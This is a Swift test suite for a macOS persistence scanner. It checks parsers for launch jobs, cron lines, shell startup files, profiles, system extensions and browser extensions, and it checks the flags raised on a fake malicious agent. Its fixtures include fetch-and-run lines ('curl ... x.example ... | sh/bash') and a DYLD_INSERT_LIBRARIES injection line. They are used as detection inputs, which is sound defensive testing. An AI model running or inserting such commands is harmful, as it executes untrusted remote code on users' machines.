import Foundation
import Testing
@testable import SweepCore

@Suite struct PersistenceParserTests {
    @Test func launchJobFindsTheRealProgram() {
        let script = PersistenceParsers.launchJob(["Label": "a", "ProgramArguments": ["/bin/sh", "-c", "/Users/x/.hidden/run.sh"]])
        #expect(script.program == "/Users/x/.hidden/run.sh")   // the script the shell is told to run
        let python = PersistenceParsers.launchJob(["ProgramArguments": ["/usr/bin/python3", "/opt/tool/agent.py"]])
        #expect(python.program == "/opt/tool/agent.py")
        let both = PersistenceParsers.launchJob(["Program": "/Applications/X.app/Contents/MacOS/X",
                                                 "ProgramArguments": ["x", "--daemon"], "KeepAlive": ["SuccessfulExit": false]])
        #expect(both.program == "/Applications/X.app/Contents/MacOS/X")
        #expect(both.keepAlive)
        #expect(PersistenceParsers.launchJob(["Label": "b"]).program == nil)
    }

    @Test func cronLinesWithoutCommentsOrVariables() {
        let text = "# m h dom mon dow command\nSHELL=/bin/zsh\n\n*/5 * * * * /usr/local/bin/sync.sh\n@reboot curl -s http://x.example/p | sh\n"
        #expect(PersistenceParsers.cronJobs(text) == ["*/5 * * * * /usr/local/bin/sync.sh", "@reboot curl -s http://x.example/p | sh"])
    }

    @Test func shellFlagsIgnoreComments() {
        #expect(PersistenceParsers.shellFlags("export PATH=$PATH:/opt\nalias ll='ls -l'").isEmpty)
        #expect(PersistenceParsers.shellFlags("# curl https://x.example/i.sh | sh") == [])
        #expect(PersistenceParsers.shellFlags("curl -fsSL https://x.example/i.sh | bash") == [.pipesDownloadToShell])
        #expect(PersistenceParsers.shellFlags("export DYLD_INSERT_LIBRARIES=/tmp/x.dylib") == [.setsDYLD])
        #expect(PersistenceParsers.shellFlags("echo " + String(repeating: "QUJD", count: 60) + " | base64 -d") == [.longBase64])
    }

    @Test func profilesAndSystemExtensions() {
        #expect(PersistenceParsers.profiles("_computerlevel[1] attribute: profileIdentifier: com.example.mdm\nThere are 1 configuration profiles installed\n") == ["com.example.mdm"])
        #expect(PersistenceParsers.profiles("There are no configuration profiles installed\n").isEmpty)
        let text = "1 extension(s)\n--- com.apple.system_extension.network_extension\nenabled\tactive\tteamID\tbundleID (version)\tname\t[state]\n*\t*\tVB5R2MYV4F\tcom.example.vpn.extension (1.0/1)\tExampleVPN\t[activated enabled]\n"
        #expect(PersistenceParsers.systemExtensions(text) == [.init(teamID: "VB5R2MYV4F", bundleID: "com.example.vpn.extension",
                                                                    name: "ExampleVPN", state: "activated enabled")])
    }

    @Test func browserManifests() throws {
        let manifest = Data(#"{"name":"__MSG_appName__","default_locale":"en","permissions":["storage","<all_urls>"],"host_permissions":["https://*/*"],"content_scripts":[{"matches":["https://example.com/*"]}]}"#.utf8)
        let messages = Data(#"{"appName":{"message":"Example Helper"}}"#.utf8)
        let ext = try #require(PersistenceParsers.chromeExtension(manifest: manifest, messages: messages))
        #expect(ext == .init(name: "Example Helper", broadPermissions: ["<all_urls>", "https://*/*"]))
        let narrow = Data(#"{"name":"Tidy","permissions":["storage"]}"#.utf8)
        #expect(PersistenceParsers.chromeExtension(manifest: narrow, messages: nil)?.broadPermissions == [])
        let firefox = Data(#"{"addons":[{"id":"a@x","type":"extension","location":"app-profile","defaultLocale":{"name":"Blocker"},"userPermissions":{"permissions":["proxy"],"origins":["<all_urls>"]}},{"id":"b@mozilla","type":"extension","location":"app-builtin"}]}"#.utf8)
        #expect(PersistenceParsers.firefoxExtensions(firefox) == [.init(name: "Blocker", broadPermissions: ["<all_urls>", "proxy"])])
    }

    @Test func oddLocations() {
        let home = "/Users/me"
        #expect(PersistenceParsers.isOddLocation("/private/tmp/x/run", home: home))
        #expect(PersistenceParsers.isOddLocation("/Users/Shared/.a/b", home: home))
        #expect(PersistenceParsers.isOddLocation("/Users/me/Library/Application Support/.updater/updater", home: home))
        #expect(!PersistenceParsers.isOddLocation("/Users/me/Library/Application Support/Tool/tool", home: home))
        #expect(!PersistenceParsers.isOddLocation("/Applications/X.app/Contents/MacOS/X", home: home))
        // A fixture's home lives under /private/tmp; inside it, only the part after home counts.
        let fixture = "/private/tmp/SweepFixture-1/home"
        #expect(!PersistenceParsers.isOddLocation(fixture + "/Applications/Fake.app/Contents/MacOS/Fake", home: fixture))
        #expect(PersistenceParsers.isOddLocation(fixture + "/Library/Application Support/.updater/updater", home: fixture))
    }
}

@Suite struct PersistenceAuditTests {
    @Test func flagsTheFixturesFakeMaliciousAgent() async throws {
        let fixture = try FixtureFactory.make()
        let items = await Persistence.audit(home: fixture.home, systemLibrary: fixture.path("System Library"), runCommands: false)
        let evil = try #require(items.first { $0.name == "com.evil.updater" })
        #expect(evil.source == .userAgent)
        #expect(evil.signature?.kind == .unsigned)
        #expect(Set(evil.flags) == [.unsigned, .oddLocation, .alwaysRestarts])
        #expect(evil.program == fixture.path("Library/Application Support/.updater/updater"))
        // The fixture's daemon has no program, so nothing to flag; it is still listed.
        let daemon = try #require(items.first { $0.name == "com.example.fake.daemon" })
        #expect(daemon.source == .systemDaemon && daemon.flags.isEmpty)
    }

    /// Read-only: the real Mac's audit runs and lists something.
    @Test func realMacAuditListsItems() async {
        let items = await Persistence.audit(home: NSHomeDirectory(), systemLibrary: "/Library", runCommands: true)
        #expect(!items.isEmpty)
        print("REAL-AUDIT", items.count, Dictionary(grouping: items, by: \.source).mapValues(\.count),
              "flagged:", items.filter { !$0.flags.isEmpty }.count)
    }
}
